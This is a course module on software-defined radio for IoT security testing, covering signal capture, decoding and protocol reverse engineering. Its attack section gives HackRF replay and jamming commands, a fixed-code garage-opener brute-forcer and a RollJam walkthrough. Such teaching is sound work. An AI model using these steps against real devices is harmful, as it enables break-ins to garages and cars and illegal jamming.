# Software Defined Radio (SDR) for IoT Security

## Learning Objectives
- Understand SDR fundamentals and radio frequency concepts for IoT
- Set up SDR hardware and software for IoT signal analysis
- Capture, analyze, and decode proprietary IoT radio protocols
- Perform replay, jamming, and injection attacks using SDR
- Reverse engineer unknown wireless protocols

## 1. SDR Fundamentals

### 1.1 SDR Hardware Options
```
SDR Hardware Comparison for IoT Testing:
┌──────────────┬───────────┬──────────────┬──────────┬──────────┐
│ Device       │ Freq Range│ Bandwidth    │ TX Cap.  │ Price    │
├──────────────┼───────────┼──────────────┼──────────┼──────────┤
│ RTL-SDR v3   │ 24-1766MHz│ 2.4 MHz      │ No       │ ~$25     │
│ HackRF One   │ 1-6000MHz │ 20 MHz       │ Yes      │ ~$300    │
│ YARD Stick   │ 300-928MHz│ N/A          │ Yes      │ ~$100    │
│ BladeRF 2.0  │ 47-6000MHz│ 56 MHz       │ Yes      │ ~$480    │
│ USRP B200    │ 70-6000MHz│ 56 MHz       │ Yes      │ ~$1300   │
│ LimeSDR Mini │ 10-3500MHz│ 30.72 MHz    │ Yes      │ ~$200    │
│ PlutoSDR     │ 325-3800  │ 20 MHz       │ Yes      │ ~$150    │
│ Flipper Zero │ Sub-1GHz  │ Limited      │ Yes      │ ~$170    │
└──────────────┴───────────┴──────────────┴──────────┴──────────┘

Common IoT Frequencies:
- 315 MHz: Garage doors, car key fobs (US)
- 433 MHz: Weather stations, doorbells, sensors (EU/Global)
- 868 MHz: LoRa, Z-Wave, smart meters (EU)
- 915 MHz: LoRa, Z-Wave (US)
- 2.4 GHz: WiFi, Bluetooth, Zigbee, Thread
- 5.8 GHz: WiFi 5/6, some drones
```

### 1.2 SDR Software Setup
```bash
# Essential SDR software stack
sudo apt update && sudo apt install -y \
  gnuradio gnuradio-dev \
  gqrx-sdr \
  rtl-sdr librtlsdr-dev \
  hackrf libhackrf-dev \
  inspectrum \
  audacity \
  python3-numpy python3-scipy

# Install URH (Universal Radio Hacker) - best for IoT protocol RE
pip install urh

# Install GNU Radio Out-of-Tree Modules for IoT
# gr-lora (LoRa demodulation)
git clone https://github.com/rpp0/gr-lora.git
cd gr-lora && mkdir build && cd build
cmake .. && make -j$(nproc) && sudo make install

# gr-ieee802-15-4 (Zigbee/802.15.4)
git clone https://github.com/bastibl/gr-ieee802-15-4.git
cd gr-ieee802-15-4 && mkdir build && cd build
cmake .. && make -j$(nproc) && sudo make install

# gr-bluetooth (Bluetooth)
git clone https://github.com/greatscottgadgets/gr-bluetooth.git

# Install rtl_433 for IoT sensor decoding
git clone https://github.com/merbanan/rtl_433.git
cd rtl_433 && mkdir build && cd build
cmake .. && make -j$(nproc) && sudo make install

# Verify SDR hardware
rtl_test          # Test RTL-SDR
hackrf_info       # Test HackRF
```

## 2. Signal Discovery & Analysis

### 2.1 Spectrum Scanning
```bash
# Wide-band spectrum scan with rtl_power
rtl_power -f 300M:1G:100k -g 40 -i 10 -e 1h scan_results.csv

# Visualize with heatmap
python3 -c "
import numpy as np
import matplotlib.pyplot as plt
import csv

data = []
with open('scan_results.csv') as f:
    for row in csv.reader(f):
        if len(row) > 6:
            data.append([float(x) for x in row[6:]])

plt.figure(figsize=(20, 10))
plt.imshow(np.array(data).T, aspect='auto', cmap='viridis')
plt.colorbar(label='Power (dB)')
plt.title('RF Spectrum Heatmap (300MHz - 1GHz)')
plt.xlabel('Time')
plt.ylabel('Frequency Bin')
plt.savefig('spectrum_heatmap.png', dpi=150)
plt.show()
"

# Real-time spectrum with GQRX
gqrx  # GUI application

# Quick scan for IoT signals at common frequencies
for freq in 315000000 433920000 868000000 915000000; do
  echo "Scanning $(($freq/1000000))MHz..."
  timeout 10 rtl_power -f ${freq}:$((freq+2000000)):10k -g 40 -i 1 -1 /tmp/scan_${freq}.csv
done
```

### 2.2 Automatic IoT Signal Decoding with rtl_433
```bash
# rtl_433 supports 200+ IoT device protocols out of the box
# Run with auto-detection
rtl_433 -f 433.92M

# Output as JSON for processing
rtl_433 -f 433.92M -F json

# Multi-frequency monitoring
rtl_433 -f 315M -f 433.92M -f 868M -H 30

# Log to file with timestamps
rtl_433 -f 433.92M -F json -F csv:iot_signals.csv

# Analyze specific protocol
rtl_433 -f 433.92M -R 1    # Silvercrest remote
rtl_433 -f 433.92M -R 12   # Oregon Scientific sensors
rtl_433 -f 433.92M -R 73   # LaCrosse weather station

# Dump raw signal for analysis
rtl_433 -f 433.92M -S all  # Save all signals as .cu8 files

# Example output:
# time: 2024-01-01 12:00:00
# model: Acurite-Tower  id: 12345  channel: A
# temperature_C: 22.3  humidity: 45  battery_ok: 1
```

### 2.3 Signal Recording & Analysis
```bash
# Record raw IQ samples
# RTL-SDR
rtl_sdr -f 433920000 -s 2000000 -g 40 capture_433.raw

# HackRF
hackrf_transfer -r capture_433.raw -f 433920000 -s 2000000 -g 40 -l 32

# Convert and analyze with inspectrum
inspectrum capture_433.raw
# In inspectrum:
# 1. Set sample rate (2000000)
# 2. Zoom to find signal bursts
# 3. Add derived plot > Add amplitude plot
# 4. Measure symbol rate and modulation

# Using URH for complete protocol analysis
urh  # Open GUI
# 1. Record or load signal
# 2. Automatic interpretation (ASK/FSK/PSK detection)
# 3. Demodulate and decode
# 4. Protocol analysis and fuzzing
```

## 3. Protocol Reverse Engineering

### 3.1 Identifying Modulation
```python
#!/usr/bin/env python3
"""Analyze captured IoT signal to identify modulation scheme"""

import numpy as np
from scipy import signal as sig
import matplotlib.pyplot as plt

class SignalAnalyzer:
    def __init__(self, filename, sample_rate=2e6):
        self.sample_rate = sample_rate
        # Load IQ samples (interleaved uint8 from RTL-SDR)
        raw = np.fromfile(filename, dtype=np.uint8)
        # Convert to complex float
        iq = raw.astype(np.float32) - 127.5
        self.samples = iq[0::2] + 1j * iq[1::2]

    def plot_spectrogram(self):
        """Time-frequency analysis"""
        plt.figure(figsize=(15, 8))
        plt.specgram(self.samples, NFFT=1024, Fs=self.sample_rate, noverlap=512)
        plt.xlabel('Time (s)')
        plt.ylabel('Frequency (Hz)')
        plt.title('Signal Spectrogram')
        plt.colorbar(label='Power (dB)')
        plt.savefig('spectrogram.png')
        plt.show()

    def detect_modulation(self):
        """Basic modulation detection"""
        # Amplitude analysis (for OOK/ASK)
        amplitude = np.abs(self.samples)
        amp_std = np.std(amplitude)
        amp_mean = np.mean(amplitude)

        # Phase analysis (for FSK/PSK)
        phase = np.angle(self.samples)
        inst_freq = np.diff(np.unwrap(phase)) * self.sample_rate / (2 * np.pi)

        # Frequency deviation (for FSK)
        freq_std = np.std(inst_freq)

        print(f"[*] Signal Statistics:")
        print(f"  Amplitude: mean={amp_mean:.2f}, std={amp_std:.2f}")
        print(f"  Frequency deviation: std={freq_std:.0f} Hz")

        if amp_std / amp_mean > 0.5:
            print("[*] Likely modulation: OOK/ASK (high amplitude variation)")
        elif freq_std > 10000:
            print("[*] Likely modulation: FSK (high frequency deviation)")
        else:
            print("[*] Likely modulation: PSK or continuous carrier")

        return {
            "amp_variation": amp_std / amp_mean,
            "freq_deviation": freq_std
        }

    def find_symbol_rate(self):
        """Estimate symbol rate from amplitude transitions"""
        amplitude = np.abs(self.samples)
        threshold = np.mean(amplitude)

        # Find transitions
        binary = (amplitude > threshold).astype(int)
        transitions = np.diff(binary)
        transition_indices = np.where(transitions != 0)[0]

        if len(transition_indices) > 2:
            intervals = np.diff(transition_indices)
            median_interval = np.median(intervals)
            symbol_rate = self.sample_rate / median_interval
            print(f"[*] Estimated symbol rate: {symbol_rate:.0f} baud")
            return symbol_rate
        return None

analyzer = SignalAnalyzer("capture_433.raw")
analyzer.detect_modulation()
analyzer.find_symbol_rate()
analyzer.plot_spectrogram()
```

### 3.2 Decoding OOK/ASK Signals (Most Common in IoT)
```python
#!/usr/bin/env python3
"""Decode OOK (On-Off Keying) signals from IoT devices"""

import numpy as np

class OOKDecoder:
    """
    OOK is the most common modulation for cheap IoT devices:
    - Garage door openers
    - Car key fobs
    - Wireless doorbells
    - Temperature sensors
    - Motion detectors
    """

    def __init__(self, samples, sample_rate=2e6):
        self.samples = samples
        self.sample_rate = sample_rate

    def demodulate(self, threshold=None):
        """Convert IQ samples to binary"""
        amplitude = np.abs(self.samples)

        if threshold is None:
            threshold = (np.max(amplitude) + np.min(amplitude)) / 2

        binary = (amplitude > threshold).astype(int)
        return binary

    def extract_pulses(self, binary):
        """Extract pulse widths (key to protocol identification)"""
        transitions = np.diff(binary)
        rising = np.where(transitions == 1)[0]
        falling = np.where(transitions == -1)[0]

        pulses = []
        for i in range(min(len(rising), len(falling))):
            if falling[i] > rising[i]:
                high_time = (falling[i] - rising[i]) / self.sample_rate * 1e6  # microseconds
                if i + 1 < len(rising):
                    low_time = (rising[i+1] - falling[i]) / self.sample_rate * 1e6
                else:
                    low_time = 0
                pulses.append({"high_us": high_time, "low_us": low_time})

        return pulses

    def decode_manchester(self, pulses, bit_time_us=500):
        """Decode Manchester encoding (common in IoT)"""
        bits = []
        for pulse in pulses:
            if abs(pulse["high_us"] - bit_time_us) < bit_time_us * 0.3:
                if abs(pulse["low_us"] - bit_time_us) < bit_time_us * 0.3:
                    bits.append('1')  # Short high + short low = 1
                elif abs(pulse["low_us"] - 2*bit_time_us) < bit_time_us * 0.3:
                    bits.append('10')  # Short high + long low = 10
            elif abs(pulse["high_us"] - 2*bit_time_us) < bit_time_us * 0.3:
                bits.append('0')  # Long high = 0

        return ''.join(bits)

    def identify_protocol(self, pulses):
        """Identify IoT protocol from pulse patterns"""
        if not pulses:
            return "Unknown"

        avg_high = np.mean([p["high_us"] for p in pulses])
        avg_low = np.mean([p["low_us"] for p in pulses])

        # Common IoT protocol signatures
        if 300 < avg_high < 500 and 300 < avg_low < 500:
            return "Possible: Generic 433MHz sensor (Manchester)"
        elif 100 < avg_high < 200:
            return "Possible: EV1527/PT2262 (common in remotes)"
        elif 600 < avg_high < 800:
            return "Possible: Oregon Scientific weather sensor"

        return f"Unknown (avg pulse: {avg_high:.0f}us high, {avg_low:.0f}us low)"

# Usage
raw = np.fromfile("capture_433.raw", dtype=np.uint8)
iq = (raw.astype(np.float32) - 127.5)
samples = iq[0::2] + 1j * iq[1::2]

decoder = OOKDecoder(samples)
binary = decoder.demodulate()
pulses = decoder.extract_pulses(binary)
protocol = decoder.identify_protocol(pulses)
print(f"[*] Protocol: {protocol}")
print(f"[*] Found {len(pulses)} pulses")
```

## 4. SDR Attacks

### 4.1 Replay Attacks
```bash
# Simple replay with HackRF
# Step 1: Record the signal
hackrf_transfer -r door_open.raw -f 433920000 -s 2000000 -g 40 -l 32

# Step 2: Replay the signal
hackrf_transfer -t door_open.raw -f 433920000 -s 2000000 -x 40

# Using Flipper Zero for quick replay
# 1. Go to Sub-GHz > Read
# 2. Capture signal from remote/sensor
# 3. Go to Sub-GHz > Saved > Send

# Using rpitx (Raspberry Pi as transmitter)
# Convert raw IQ to rpitx format
sudo rpitx -m IQ -i door_open.iq -f 433920000 -s 2000000

# GNU Radio replay flowgraph
# File Source -> Throttle -> osmocom Sink (HackRF)
```

### 4.2 Brute-Force Fixed Code Systems
```python
#!/usr/bin/env python3
"""Brute-force fixed-code garage door / gate openers"""

import numpy as np
import subprocess
import time

class FixedCodeBruteForce:
    """
    Many older IoT devices use fixed codes:
    - PT2262/PT2272: 20-bit code (2^20 = 1,048,576 combinations)
    - EV1527: 20-bit code
    - HT6P20B: 22-bit code
    - Some use DIP switches: 8-12 bit (256-4096 combinations)
    """

    def __init__(self, freq=433920000, bit_time_us=350):
        self.freq = freq
        self.bit_time_us = bit_time_us
        self.sample_rate = 2000000

    def generate_pt2262_signal(self, code, repeat=5):
        """Generate PT2262 compatible signal"""
        samples_per_bit = int(self.sample_rate * self.bit_time_us / 1e6)

        signal = []
        for _ in range(repeat):
            for bit in format(code, '020b'):
                if bit == '1':
                    # PT2262 '1': 3T high, 1T low
                    signal.extend([1.0] * (3 * samples_per_bit))
                    signal.extend([0.0] * samples_per_bit)
                else:
                    # PT2262 '0': 1T high, 3T low
                    signal.extend([1.0] * samples_per_bit)
                    signal.extend([0.0] * (3 * samples_per_bit))

            # Sync pulse: 1T high, 31T low
            signal.extend([1.0] * samples_per_bit)
            signal.extend([0.0] * (31 * samples_per_bit))

        return np.array(signal, dtype=np.float32)

    def brute_force_dip_switch(self, num_bits=10):
        """Brute-force DIP switch based systems (practical for <=12 bits)"""
        total = 2 ** num_bits
        print(f"[*] Brute-forcing {num_bits}-bit code ({total} combinations)")
        print(f"[*] Estimated time: {total * 0.1:.0f} seconds")

        for code in range(total):
            signal = self.generate_pt2262_signal(code, repeat=3)
            # Convert to IQ format and transmit
            iq = np.zeros(len(signal) * 2, dtype=np.float32)
            iq[0::2] = signal  # I component
            # Transmit via HackRF...
            if code % 100 == 0:
                print(f"[*] Progress: {code}/{total} ({code/total*100:.1f}%)")
            time.sleep(0.05)

bruteforcer = FixedCodeBruteForce()
bruteforcer.brute_force_dip_switch(num_bits=10)
```

### 4.3 Jamming Attacks
```bash
# WARNING: RF jamming is illegal in most jurisdictions
# For authorized testing only in shielded environments

# Continuous wave jamming (most basic)
hackrf_transfer -t /dev/zero -f 433920000 -s 2000000 -x 47

# Noise jamming
python3 -c "
import numpy as np
noise = np.random.randint(0, 255, 10000000, dtype=np.uint8)
noise.tofile('/tmp/noise.raw')
"
hackrf_transfer -t /tmp/noise.raw -f 433920000 -s 2000000 -x 47 -R

# Selective jamming (jam only when signal detected)
# More sophisticated - requires real-time signal detection
# Use GNU Radio with energy detector + switch

# Reactive jamming with GNU Radio
# 1. Monitor channel with RTL-SDR
# 2. When signal detected, trigger HackRF TX
# 3. This defeats rolling code by preventing receiver from getting valid signal
```

### 4.4 Rolling Code Analysis
```python
#!/usr/bin/env python3
"""
Analyze rolling code systems (KeeLoq, etc.)
Rolling codes are harder but not impossible to attack.
"""

class RollingCodeAnalyzer:
    """
    Rolling code attacks:
    1. RollJam: Jam + capture 2 codes, replay the first
    2. RollBack: If manufacturer key is known, predict codes
    3. Weak PRNG: Some implementations have predictable sequences
    """

    def __init__(self):
        self.captured_codes = []

    def rolljam_attack(self):
        """
        RollJam Attack Flow:
        1. Victim presses remote button
        2. Attacker jams the signal AND captures it (code A)
        3. Victim presses again (thinking first didn't work)
        4. Attacker jams AND captures second code (code B)
        5. Attacker replays code A (receiver accepts it)
        6. Attacker now has unused valid code B for later use

        Requires:
        - 2 radios (1 for jamming, 1 for receiving)
        - Precise timing
        - Narrow-band jamming to not block own receiver
        """
        print("""
        RollJam Setup:
        ┌──────────┐                    ┌──────────┐
        │  Remote  │ ─── Code A ───X──> │ Receiver │
        │  (victim)│                    │  (car)   │
        └──────────┘                    └──────────┘
              │                               ^
              │ Code A (captured)              │ Jammed
              v                               │
        ┌──────────┐                    ┌──────────┐
        │ SDR RX   │                    │ SDR TX   │
        │ (capture)│                    │  (jam)   │
        └──────────┘                    └──────────┘
              │
              │ Store code A
              v
        [Victim presses again]
        ┌──────────┐                    ┌──────────┐
        │  Remote  │ ─── Code B ───X──> │ Receiver │
        │          │                    │          │
        └──────────┘                    └──────────┘
              │                               ^
              │ Code B (captured)              │ Jammed again
              v                               │
        [Attacker replays Code A → receiver accepts]
        [Attacker keeps Code B for future use]
        """)

    def analyze_code_sequence(self, codes):
        """Analyze captured rolling codes for patterns"""
        print(f"[*] Analyzing {len(codes)} captured codes...")

        # Check for sequential patterns
        diffs = [codes[i+1] - codes[i] for i in range(len(codes)-1)]
        print(f"[*] Code differences: {diffs}")

        # Check for weak PRNG
        if len(set(diffs)) == 1:
            print("[VULN] Linear code progression detected!")
            print(f"[*] Next predicted code: {codes[-1] + diffs[0]}")

analyzer = RollingCodeAnalyzer()
analyzer.rolljam_attack()
```

## 5. GNU Radio for IoT Protocol Analysis

### 5.1 Basic IoT Receiver Flowgraph
```python
#!/usr/bin/env python3
"""GNU Radio flowgraph for IoT signal reception"""

from gnuradio import gr, blocks, analog, filter, digital
from gnuradio.filter import firdes
import osmosdr

class IoTReceiver(gr.top_block):
    def __init__(self, freq=433.92e6, sample_rate=2e6):
        gr.top_block.__init__(self, "IoT Receiver")

        # Source (RTL-SDR or HackRF)
        self.source = osmosdr.source(args="rtl=0")
        self.source.set_sample_rate(sample_rate)
        self.source.set_center_freq(freq)
        self.source.set_gain(40)

        # Low-pass filter
        self.lpf = filter.fir_filter_ccf(
            1,
            firdes.low_pass(1, sample_rate, 100e3, 50e3)
        )

        # AM demodulation (for OOK/ASK)
        self.demod = blocks.complex_to_mag(1)

        # Binary slicer
        self.slicer = digital.binary_slicer_fb()

        # File sink for decoded bits
        self.sink = blocks.file_sink(gr.sizeof_char, "decoded_bits.bin")

        # Connect flowgraph
        self.connect(self.source, self.lpf, self.demod, self.slicer, self.sink)

if __name__ == "__main__":
    receiver = IoTReceiver(freq=433.92e6)
    print("[*] Starting IoT receiver on 433.92 MHz...")
    receiver.run()
```

## 6. Hands-On Lab: SDR IoT Assessment

### Lab Setup
```bash
# Minimum hardware: RTL-SDR v3 dongle (~$25)
# Recommended: HackRF One for TX capability

# Test targets (legal to analyze your own devices):
# - Wireless weather station (433 MHz)
# - Wireless doorbell
# - Car tire pressure sensors (315/433 MHz)
# - Smart home remotes
# - LoRa development board

# Virtual SDR lab (no hardware needed)
# Use pre-recorded IQ samples
wget https://github.com/merbanan/rtl_433_tests/archive/master.zip
unzip master.zip
# Replay samples through rtl_433
rtl_433 -r captured_signal.cu8
```

### Exercise Checklist
1. Set up SDR hardware and verify reception
2. Perform wideband spectrum scan (300MHz-1GHz)
3. Identify and catalog IoT signals in your environment
4. Capture and decode a 433MHz sensor transmission
5. Reverse engineer the protocol using URH or inspectrum
6. Perform replay attack on a test device
7. Analyze rolling code system (capture multiple presses)
8. Create a GNU Radio flowgraph for custom IoT receiver
9. Document all protocols found with modulation and encoding details

## Summary
- SDR provides universal access to IoT radio communications
- rtl_433 decodes 200+ IoT protocols automatically
- OOK/ASK is the most common modulation for cheap IoT sensors
- Replay attacks work against fixed-code systems
- Rolling codes can be defeated with RollJam technique
- Protocol reverse engineering follows: capture, identify modulation, extract symbols, decode protocol
- GNU Radio and URH are essential tools for IoT wireless testing

---
*Next Module: [Web & Mobile App Testing](../08-web-mobile-cloud/web-app-testing.md)*
